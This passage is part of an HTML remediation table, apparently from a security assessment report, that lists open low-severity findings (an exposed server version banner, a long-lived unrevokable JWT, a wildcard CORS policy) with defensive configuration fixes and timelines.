      <td><code>61–90 Days</code></td>
      <td>Set <code>server_tokens off;</code> in the OpenResty/Nginx configuration to suppress exact software version banners from the <code>Server</code> HTTP response header.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>INFO-001</code></td>
      <td>Extended 7-Day Unrevokable RS256 JWT Lifetime</td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><code>61–90 Days</code></td>
      <td>Reduce RS256 access-token TTL, adopt rotating refresh tokens, and enforce server-side token revocation on logout and credential updates.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>INFO-002</code></td>
      <td>Permissive Wildcard CORS Policy on Workshop API Endpoints</td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><code>61–90 Days</code></td>
      <td>Replace <code>access-control-allow-origin: *</code> on <code>/workshop/api/*</code> responses with a strict allowlist of trusted frontend origins.</td>
      <td>Open</td>
    </tr>
  </tbody>
</table>
